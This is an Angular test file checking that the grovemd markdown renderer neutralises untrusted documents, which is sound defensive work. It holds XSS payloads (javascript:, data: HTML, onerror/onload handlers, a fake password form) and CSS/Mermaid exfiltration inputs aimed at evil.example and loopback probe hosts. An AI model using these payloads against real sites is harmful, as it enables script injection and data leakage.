import { Component, signal } from '@angular/core';
import mermaid from 'mermaid';
import { ComponentFixture, TestBed } from '@angular/core/testing';
import { DocRendererComponent } from './doc-renderer.component';
import { DlNodeComponent } from 'grovemd-renderer/editor';
import { DlNode } from 'grovemd-renderer/doclang';
import { AssetResolver, LinkResolver } from 'grovemd-renderer';

/**
 * The guarantees the package makes to a host rendering untrusted documents.
 * The resolvers here are the most permissive a host could write — every href
 * internal or external as written, every src passed through — so whatever
 * is dropped below is dropped by the renderer itself.
 */

const passThroughLinks: LinkResolver = href =>
  /^[a-z]+:/i.test(href) ? { kind: 'external', href } : { kind: 'internal', href, route: href };
const passThroughAssets: AssetResolver = src => src;

@Component({
  standalone: true,
  imports: [DocRendererComponent],
  template: `<grovemd-renderer [markdown]="markdown()" [linkResolver]="links" [assetResolver]="assets"/>`,
})
class HostComponent {
  readonly markdown = signal<string | null>(null);
  readonly links = passThroughLinks;
  readonly assets = passThroughAssets;
}

const UNSAFE = [
  'javascript:alert(1)',
  ' JaVaScRiPt:alert(1)',
  '&#106;avascript:alert(1)',
  'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
  'vbscript:msgbox(1)',
  'file:///etc/passwd',
  'blob:https://example.com/x',
  '//127.0.0.1:9/a',
  '/\\127.0.0.1:9/b',
];

let fixture: ComponentFixture<HostComponent>;

type Ready = string | ((root: HTMLElement) => boolean);

/** Every formula has been rendered (KaTeX loads on the first one). */
const allMath: Ready = root => {
  const math = Array.from(root.querySelectorAll('.math-inline, .math-block'));
  return math.length > 0 && math.every(el => el.childElementCount > 0);
};

async function render(md: string, ready: Ready = 'dl-node'): Promise<HTMLElement> {
  fixture = TestBed.createComponent(HostComponent);
  fixture.componentInstance.markdown.set(md);
  const root = fixture.nativeElement as HTMLElement;
  const deadline = Date.now() + 8000;
  for (;;) {
    fixture.detectChanges();
    if (typeof ready === 'string' ? root.querySelector(ready) : ready(root)) return root;
    if (Date.now() > deadline) throw new Error('timed out waiting for render');
    await new Promise(resolve => setTimeout(resolve, 10));
  }
}

function hrefsAndSrcs(root: HTMLElement): string[] {
  return Array.from(root.querySelectorAll('[href], [src]'))
    .map(el => el.getAttribute('href') ?? el.getAttribute('src') ?? '');
}

describe('renderer security, with pass-through resolvers', () => {
  for (const url of UNSAFE) {
    it(`emits no link or image for ${url.trim()}`, async () => {
      const root = await render(`[t](${url}) ![i](${url}) <${url.trim()}>`);
      expect(root.querySelector('a, img')).toBeNull();
    });
  }

  it('emits only http(s), mailto and scheme-less URLs', async () => {
    const root = await render(
      UNSAFE.map(u => `[x](${u})`).join(' ') + ' [ok](https://example.com/) ![ok](p.png)', 'img');
    for (const url of hrefsAndSrcs(root)) {
      expect(url).toMatch(/^(https?:\/\/|mailto:|[^:]*$)/i);
    }
    expect(hrefsAndSrcs(root).length).toBe(2);
  });

  it('drops raw HTML, block and inline', async () => {
    const root = await render(
      '<script>alert(1)</script>\n\n<iframe src="https://example.com"></iframe>\n\n'
      + 'a <img src=x onerror="alert(1)"> <svg onload="alert(1)"></svg> <b style="x">b</b>',
    );
    expect(root.querySelector('script, iframe, img, svg, b, [onerror], [onload]')).toBeNull();
    expect(root.textContent).not.toContain('alert');
  });

  it('renders KaTeX untrusted: no links, no HTML extensions', async () => {
    const root = await render(
      '$\\href{javascript:alert(1)}{a}$ $\\url{https://example.com}$ '
      + '$\\htmlClass{x}{b}$ $\\htmlStyle{color:red}{c}$ $\\htmlData{foo=bar}{d}$',
      allMath,
    );
    const math = root.querySelectorAll('.math-inline');
    expect(math.length).toBe(5);
    expect(root.querySelector('.math-inline a, .math-inline .x, .math-inline [data-foo]')).toBeNull();
  });

  it('renders Mermaid strictly: no handlers, no javascript: targets', async () => {
    const root = await render(
      '```mermaid\ngraph TD\n  A["<img src=x onerror=alert(1)><script>alert(2)</script>"] --> B\n'
      + '  click A "javascript:alert(3)"\n  click B callback\n```',
      '.mermaid-diagram svg',
    );
    const svg = root.querySelector('.mermaid-diagram svg')!;
    expect(svg.querySelector('script, [onerror], [onclick]')).toBeNull();
    expect(svg.innerHTML).not.toContain('javascript:');
  });

  it('renders code as text, never as markup', async () => {
    const root = await render('```html\n<img src=x onerror=alert(1)>\n```\n\n```\n<b>x</b>\n```');
    expect(root.querySelector('pre img, pre b')).toBeNull();
    expect(root.querySelector('pre')?.textContent).toContain('<img src=x onerror=alert(1)>');
  });
});

const PROBE = '__grovemd_probe__';

function probedRequests(): string[] {
  return performance.getEntriesByType('resource').map(e => e.name).filter(n => n.includes(PROBE));
}

/** Every attribute value; label text may show a payload as text, attributes must not carry it. */
function attributeValues(root: Element): string[] {
  return Array.from(root.querySelectorAll('*')).flatMap(el => Array.from(el.attributes).map(a => a.value));
}

function styleText(root: Element): string {
  const attrs = Array.from(root.querySelectorAll('[style]')).map(el => el.getAttribute('style') ?? '');
  const sheets = Array.from(root.querySelectorAll('style')).map(el => el.textContent ?? '');
  return [...attrs, ...sheets].join('\n');
}

/** Chrome keeps 250 entries by default; a full buffer would hide a probe. */
function clearRequests(): void {
  performance.setResourceTimingBufferSize(100000);
  performance.clearResourceTimings();
}

describe('Mermaid output, with pass-through resolvers', () => {
  const ext = `http://127.0.0.1:9/${PROBE}`;

  beforeEach(clearRequests);
  const flowchart = [
    '```mermaid',
    'graph TD',
    `  A["<form action='${ext}/steal'><input type='password' name='p'><button>Sign in</button></form>"] --> B`,
    `  B["<img src='/api/v1/${PROBE}/same.png'><img src='${ext}/pixel.png'>"] --> C`,
    `  C["<a href='${ext}/label'>label link</a>"] --> D`,
    `  click B "${ext}/click"`,
    `  click C "//127.0.0.1:9/${PROBE}/proto"`,
    `  click D "/api/v1/${PROBE}/click"`,
    '```',
  ].join('\n');
  const directives = [
    '```mermaid',
    // No url() here: that alone keeps a diagram from Mermaid (see below). The keys must be denied anyway.
    `%%{init: {"fontFamily": "x; --${PROBE}-font: 1", "themeCSS": ".node rect { --${PROBE}-theme: 1 }", "htmlLabels": true, "flowchart": {"htmlLabels": true}}}%%`,
    'graph TD',
    `  E["<img src='${ext}/directive.png'>"] --> F`,
    '```',
  ].join('\n');
  const c4 = [
    '```mermaid',
    'C4Context',
    `  Person(p, "Person", "desc", $link="${ext}/c4")`,
    `  System(s, "System", "<img src='${ext}/c4img.png'>")`,
    '  Rel(p, s, "uses")',
    '```',
  ].join('\n');

  async function renderDiagrams(md: string, count: number): Promise<HTMLElement> {
    const root = await render(md, '.mermaid-diagram svg');
    const deadline = Date.now() + 8000;
    while (root.querySelectorAll('.mermaid-diagram svg').length < count) {
      if (Date.now() > deadline) throw new Error('diagrams did not render');
      fixture.detectChanges();
      await new Promise(resolve => setTimeout(resolve, 20));
    }
    await new Promise(resolve => setTimeout(resolve, 200));
    return root;
  }

  for (const [name, md] of [['a flowchart', flowchart], ['init directives', directives], ['a C4 diagram', c4]]) {
    it(`leaves no form, image or link in ${name}`, async () => {
      const root = await renderDiagrams(md, 1);
      const diagrams = root.querySelector('.mermaid-diagram')!;
      expect(diagrams.querySelector('form, input, button, textarea, select, img, image, a, foreignObject, iframe, object, embed, use'))
        .toBeNull();
      expect(diagrams.querySelector('[href], [xlink\\:href], [action], [formaction], [src]')).toBeNull();
      expect(styleText(diagrams)).not.toMatch(/url\s*\(/i);
      expect(attributeValues(diagrams).filter(v => v.includes(PROBE))).toEqual([]);
      expect(styleText(diagrams)).not.toContain(PROBE);
    });
  }

  it('lets no request leave while rendering', async () => {
    await renderDiagrams([flowchart, directives, c4].join('\n\n'), 3);
    expect(probedRequests()).toEqual([]);
  });
});

describe('Mermaid that makes the browser fetch, during layout or through its output', () => {
  const same = `/api/v1/${PROBE}`;
  const ext = `https://evil.example/${PROBE}`;

  beforeEach(clearRequests);

  /** Waits until every block is drawn or noted (or 3 s pass), then lets late fetches land. */
  async function settle(md: string, count: number): Promise<HTMLElement> {
    const root = await render(md);
    const deadline = Date.now() + 3000;
    while (root.querySelectorAll('.mermaid-diagram svg, .diagram-note').length < count && Date.now() < deadline) {
      fixture.detectChanges();
      await new Promise(resolve => setTimeout(resolve, 20));
    }
    await new Promise(resolve => setTimeout(resolve, 300));
    fixture.detectChanges();
    return root;
  }

  /** No request left, no attribute names a URL but `url(#…)`, and every block stayed code with a note. */
  async function expectRefused(codes: string[]): Promise<void> {
    const md = codes.map(c => '```mermaid\n' + c + '\n```').join('\n\n');
    const root = await settle(md, codes.length);
    expect(probedRequests()).toEqual([]);
    expect(root.querySelector('.mermaid-diagram')).toBeNull();
    expect(root.querySelectorAll('.diagram-note').length).toBe(codes.length);
    expect(attributeValues(root).filter(v => /url\s*\((?!#)/i.test(v) || v.includes(PROBE))).toEqual([]);
  }

  it('refuses presentation attributes that take a URL (a)', async () => {
    await expectRefused([
      `sequenceDiagram\nrect url(${same}/seq#p)\nA->>B: x\nend`,
      `sequenceDiagram\nrect url(${ext}/seq.svg#p)\nA->>B: x\nend`,
      `C4Context\nPerson(p, "P")\nSystem(s, "S")\nRel(p, s, "uses")\n`
        + `UpdateRelStyle(p, s, $textColor="url(${ext}/c4tc.svg#p)", $lineColor="url(${same}/c4lc#p)")`,
    ]);
  });

  it('refuses an unterminated url( in a style (b)', async () => {
    await expectRefused([
      `block-beta\n  a["x"]\n  style a mask-image:url("${same}/block`,
      `block-beta\n  a["x"]\n  style a mask-image:url("//evil.example/${PROBE}/block.png`,
      `stateDiagram-v2\n  s1 --> s2\n  style s1 mask-image:url("${same}/state`,
    ]);
  });

  it('refuses what fetches while Mermaid lays the diagram out (c)', async () => {
    await expectRefused([
      `stateDiagram-v2\n  s1 --> s2\n  classDef x mask-image:url(${same}/state-cls)\n  class s1 x`,
      `stateDiagram-v2\n  s1 --> s2\n  classDef x mask-image:\\75rl(${same}/state-esc)\n  class s1 x`,
      `stateDiagram-v2\n  s1 --> s2\n  classDef x mask-image:image-set("${same}/state-imgset" 1x)\n  class s1 x`,
      `stateDiagram-v2\n  s1 --> s2\n  style s1 mask-image:url(${same}/state-style)`,
      `flowchart LR\nA@{ img: "${same}/shape", label: "x" }\nA-->B`,
      `flowchart LR\nA@{ img: "${ext}/shape.png", label: "x" }\nA-->B`,
      `flowchart LR\nA@{ "img": "${same}/shape-q", label: "x" }\nA-->B`,
      `flowchart LR\nA["x"]-->B\nclassDef x x:src(${same}/src)\nclass A x`,
      `flowchart LR\nA["x"]-->B\nclassDef x x:1;@import "${same}/import.css"\nclass A x`,
    ]);
  });

  it('refuses the re-check\'s codes3 set', async () => {
    await expectRefused([
      `sequenceDiagram\nrect url(${same}/danger-seq#p)\nA->>B: x\nend`,
      `sequenceDiagram\nrect url(${ext}/seq-rect.svg#p)\nA->>B: x\nend`,
      `C4Context\nPerson(p, "P")\nSystem(s, "S")\nRel(p, s, "uses")\n`
        + `UpdateRelStyle(p, s, $textColor="url(${ext}/c4tc.svg#p)", $lineColor="url(${same}/c4lc#p)")`,
      `block-beta\n  a["x"]\n  style a mask-image:url("//evil.example/${PROBE}/blockq.png`,
      `block-beta\n  a["x"]\n  style a mask-image:url("${same}/blockq-same`,
      `stateDiagram-v2\n  s1 --> s2\n  classDef x mask-image:url(${ext}/state-cls.png)\n  class s1 x`,
      `stateDiagram-v2\n  s1 --> s2\n  classDef x mask-image:url(${same}/state-cls-same)\n  class s1 x`,
      `flowchart LR\nA@{ img: "${ext}/shape-img.png", label: "x" }\nA-->B`,
      `flowchart LR\nA@{ img: "${same}/danger-imgshape", label: "x" }\nA-->B`,
    ]);
  });

  it('does not count a refused diagram against the 20-diagram budget', async () => {
    const refused = `stateDiagram-v2\n  s1 --> s2\n  style s1 mask-image:url(${same}/budget)`;
    const md = [refused, ...Array.from({ length: 20 }, (_, i) => `graph TD\n  A${i} --> B${i}`)]
      .map(c => '```mermaid\n' + c + '\n```').join('\n\n');
    const root = await render(md, r => r.querySelectorAll('.mermaid-diagram svg').length >= 20);
    expect(root.querySelectorAll('.diagram-note').length).toBe(1);
  });

  it('draws ordinary diagrams with their styles and url(#…) markers intact', async () => {
    const md = ['graph TD\n  A --> B', 'sequenceDiagram\nautonumber\nA->>B: x', 'stateDiagram-v2\n  s1 --> s2',
      'classDiagram\nA <|-- B']
      .map(c => '```mermaid\n' + c + '\n```').join('\n\n');
    const root = await render(md, r => r.querySelectorAll('.mermaid-diagram svg').length === 4);
    for (const svg of Array.from(root.querySelectorAll('.mermaid-diagram svg'))) {
      expect(svg.querySelector('style')?.textContent?.length).toBeGreaterThan(100);
    }
    expect(root.querySelectorAll('.mermaid-diagram [marker-end^="url(#"]').length).toBeGreaterThan(0);
    expect(root.querySelector('.diagram-note')).toBeNull();
  });

  it('denies arrowMarkerAbsolute, which writes the page URL into every marker', async () => {
    const md = ['%%{init: {"arrowMarkerAbsolute": true}}%%', '%%{init: {"sequence": {"arrowMarkerAbsolute": true}}}%%']
      .map(init => '```mermaid\n' + init + '\nsequenceDiagram\nautonumber\nA->>B: x\n```').join('\n\n');
    const root = await render(md, r => r.querySelectorAll('.mermaid-diagram svg').length === 2);
    for (const svg of Array.from(root.querySelectorAll('.mermaid-diagram svg'))) {
      expect(svg.querySelectorAll('[marker-end^="url(#"]').length).toBeGreaterThan(0);
    }
  });

  describe('the second pass, on SVG Mermaid returned', () => {
    let spy: jasmine.Spy;

    beforeEach(() => {
      spy = spyOn(mermaid, 'render');
    });

    async function drawn(svg: string): Promise<Element> {
      spy.and.resolveTo({ svg, diagramType: 'flowchart' });
      const root = await render('```mermaid\ngraph TD\n  A --> B\n```', '.mermaid-diagram svg');
      return root.querySelector('.mermaid-diagram svg')!;
    }

    it('drops any attribute that takes a URL but keeps url(#…) (a)', async () => {
      const svg = await drawn(`<svg xmlns="http://www.w3.org/2000/svg"><rect id="r" fill="url(${same}/fill#p)"/>`
        + `<line id="l" stroke="u\\rl(${same}/stroke)" marker-end="url(#ok)"/>`
        + `<path id="p" filter="URL ( ${same}/filter )" clip-path="url(#clip)"/></svg>`);
      expect(svg.querySelector('#r')!.hasAttribute('fill')).toBeFalse();
      expect(svg.querySelector('#l')!.hasAttribute('stroke')).toBeFalse();
      expect(svg.querySelector('#l')!.getAttribute('marker-end')).toBe('url(#ok)');
      expect(svg.querySelector('#p')!.hasAttribute('filter')).toBeFalse();
      expect(svg.querySelector('#p')!.getAttribute('clip-path')).toBe('url(#clip)');
      expect(attributeValues(svg).filter(v => v.includes(PROBE))).toEqual([]);
    });

    it('drops a style attribute on an opening url(, image-set(, src( or @import, closed or not (b)', async () => {
      const svg = await drawn(`<svg xmlns="http://www.w3.org/2000/svg">`
        + `<rect id="a" style="mask-image:url(&quot;${same}/a"/>`
        + `<rect id="b" style="mask-image:image-set(&quot;${same}/b&quot; 1x)"/>`
        + `<rect id="c" style="x:src(${same}/c"/>`
        + `<rect id="d" style="mask-image:\\75rl(${same}/d)"/>`
        + `<rect id="e" style="fill:red;stroke:url(#ok)"/></svg>`);
      for (const id of ['a', 'b', 'c', 'd']) {
        expect(svg.querySelector('#' + id)!.hasAttribute('style')).withContext(id).toBeFalse();
      }
      expect(svg.querySelector('#e')!.getAttribute('style')).toBe('fill:red;stroke:url(#ok)');
    });

    for (const css of [`.a{mask-image:url("${same}/a`, `@im@importport "${same}/b";`,
      `.c{mask-image:\\75rl(${same}/c)}`, `.d{mask-image:image-set("${same}/d" 1x)}`]) {
      it(`empties a <style> holding ${css.slice(0, 24)}… (b)`, async () => {
        const svg = await drawn(`<svg xmlns="http://www.w3.org/2000/svg"><style>${css}</style><rect/></svg>`);
        expect(svg.querySelector('style')?.textContent ?? '').toBe('');
      });
    }
  });
});

describe('resolvers that return another origin', () => {
  for (const url of ['//127.0.0.1:9/x', '/\\127.0.0.1:9/y', '/\t/127.0.0.1:9/z']) {
    it(`renders no link or image for ${JSON.stringify(url)}`, async () => {
      fixture = TestBed.createComponent(HostComponent);
      const host = fixture.componentInstance as unknown as { links: LinkResolver; assets: AssetResolver };
      host.links = () => ({ kind: 'internal', href: url, route: url });
      host.assets = () => url;
      fixture.componentInstance.markdown.set('[t](a.md) ![i](b.png)');
      const root = fixture.nativeElement as HTMLElement;
      for (let i = 0; i < 100 && !root.querySelector('dl-node'); i++) {
        fixture.detectChanges();
        await new Promise(resolve => setTimeout(resolve, 10));
      }
      expect(root.querySelector('dl-node')).not.toBeNull();
      expect(root.querySelector('a, img')).toBeNull();
    });
  }
});

describe('math that tries to leave the document', () => {
  const PAYLOAD = '$\\raisebox{20em}{X}\\kern{-60em}\\rule{200em}{1em}$ and text';

  it('caps TeX sizes at 10em', async () => {
    const root = await render(PAYLOAD, allMath);
    const em = parseFloat(getComputedStyle(root.querySelector('.math-inline .katex')!).fontSize);
    const widest = Math.max(...Array.from(root.querySelectorAll<HTMLElement>('.math-inline .katex-html *'))
      .map(el => el.getBoundingClientRect().width));
    expect(widest).toBeLessThanOrEqual(10.5 * em);
  });

  it('stops runaway macro expansion', async () => {
    const root = await render('$\\def\\x{\\x\\x}\\x$', allMath);
    expect(root.querySelector('.math-inline .katex-error')).not.toBeNull();
  });

  it('keeps inline math inside the renderer box and paints nothing outside it', async () => {
    const root = await render(PAYLOAD, allMath);
    const host = root.querySelector<HTMLElement>('grovemd-renderer')!;
    const box = host.getBoundingClientRect();
    const math = root.querySelector('.math-inline')!.getBoundingClientRect();
    expect(math.left).toBeGreaterThanOrEqual(box.left - 0.5);
    expect(math.right).toBeLessThanOrEqual(box.right + 0.5);
    expect(getComputedStyle(host).contain).toContain('paint');
    expect(getComputedStyle(host).display).toBe('block');
  });

  it('clips inline math without moving it off the text baseline (in Chrome; see _blocks.scss)', async () => {
    const root = await render('Before $\\frac{a}{b}$ after', allMath);
    const math = root.querySelector<HTMLElement>('.math-inline')!;
    const clipped = root.querySelector('.math-inline .katex')!.getBoundingClientRect().top;
    math.style.overflow = 'visible';
    const unclipped = root.querySelector('.math-inline .katex')!.getBoundingClientRect().top;
    expect(getComputedStyle(math).maxWidth).toBe('100%');
    expect(Math.abs(clipped - unclipped)).toBeLessThan(0.5);
  });
});

describe('code fences named after Object.prototype members', () => {
  for (const name of ['constructor', '__proto__', 'toString']) {
    it(`renders \`\`\`${name} as plain code and keeps the rest of the document`, async () => {
      const root = await render(
        '```ts\nconst a = 1;\n```\n\n```' + name + '\nbody of ' + name + '\n```\n\nafter the fence',
        r => !!r.querySelector('.hljs-keyword') && (r.textContent ?? '').includes('after the fence'),
      );
      const labels = Array.from(root.querySelectorAll('.language-label')).map(l => l.textContent?.trim());
      expect(labels).toEqual(['TypeScript', name]);
      expect(root.textContent).toContain('body of ' + name);
    });
  }
});

describe('documents that try to freeze the page', () => {
  const diagram = (i: number) => '```mermaid\ngraph TD\n  A' + i + ' --> B' + i + '\n```';

  it('draws at most 20 diagrams and leaves the rest as code with a note', async () => {
    const md = Array.from({ length: 21 }, (_, i) => diagram(i)).join('\n\n');
    const root = await render(md, r => r.querySelectorAll('.mermaid-diagram svg').length >= 20
      && !!r.querySelector('.diagram-note'));
    await new Promise(resolve => setTimeout(resolve, 300));
    fixture.detectChanges();
    expect(root.querySelectorAll('.mermaid-diagram svg').length).toBe(20);
    const notes = root.querySelectorAll('.diagram-note');
    expect(notes.length).toBe(1);
    expect(notes[0].closest('.code-block-wrapper')?.textContent).toContain('A20 --> B20');
  });

  it('renders one diagram at a time', async () => {
    const real = mermaid.render.bind(mermaid);
    let inFlight = 0;
    let most = 0;
    spyOn(mermaid, 'render').and.callFake(async (...args: Parameters<typeof mermaid.render>) => {
      most = Math.max(most, ++inFlight);
      try {
        return await real(...args);
      } finally {
        inFlight--;
      }
    });
    await render([0, 1, 2, 3].map(diagram).join('\n\n'), r => r.querySelectorAll('.mermaid-diagram svg').length === 4);
    expect(most).toBe(1);
  });

  it('does not highlight a code block above 64 KB', async () => {
    const big = 'const a = 1;\n'.repeat(Math.ceil(65 * 1024 / 13));
    const root = await render('```ts\nlet small = 2;\n```\n\n```ts\n' + big + '```', '.hljs-keyword');
    const blocks = root.querySelectorAll('code.language-ts');
    expect(blocks[0].querySelector('.hljs-keyword')).not.toBeNull();
    expect(blocks[1].querySelector('.hljs-keyword')).toBeNull();
    expect(blocks[1].textContent?.length).toBeGreaterThan(64 * 1024);
  });
});

describe('DlNodeComponent on DocLang it did not convert', () => {
  let nodeFixture: ComponentFixture<DlNodeComponent>;

  function renderNode(node: DlNode): HTMLElement {
    nodeFixture = TestBed.createComponent(DlNodeComponent);
    nodeFixture.componentRef.setInput('node', node);
    nodeFixture.detectChanges();
    return nodeFixture.nativeElement as HTMLElement;
  }

  for (const url of UNSAFE) {
    it(`renders no anchor or image for ${url.trim()}`, () => {
      const root = renderNode({
        type: 'p',
        children: [{ text: 'x', link: url }, { type: 'img', src: url }],
      });
      expect(root.querySelector('a, img')).toBeNull();
    });
  }

  it('caps DocLang nested 1000 deep at 32 levels and keeps the text', () => {
    let node: DlNode = { type: 'p', children: [{ text: 'innermost' }] };
    for (let i = 0; i < 1000; i++) node = { type: 'quote', children: [node, 'level ' + i] as DlNode[] };
    const root = renderNode(node);
    expect(root.querySelectorAll('blockquote').length).toBeLessThanOrEqual(32);
    expect(root.textContent).toContain('innermost');
    expect(root.textContent).toContain('level 0');
  });

  it('accepts only hex colours in style fields', () => {
    const root = renderNode({
      text: 'x',
      color: 'red; background: url(https://example.com/track)',
      background: 'expression(alert(1))',
    });
    const span = root.querySelector('span')!;
    expect(span.getAttribute('style') ?? '').not.toContain('url(');
    expect(span.style.color).toBe('');
    expect(span.style.backgroundColor).toBe('');
  });

  it('accepts only plain icon names', () => {
    const root = renderNode({ type: 'bi', icon: 'x" onmouseover="alert(1)' });
    expect(root.querySelector('i')).toBeNull();
  });
});
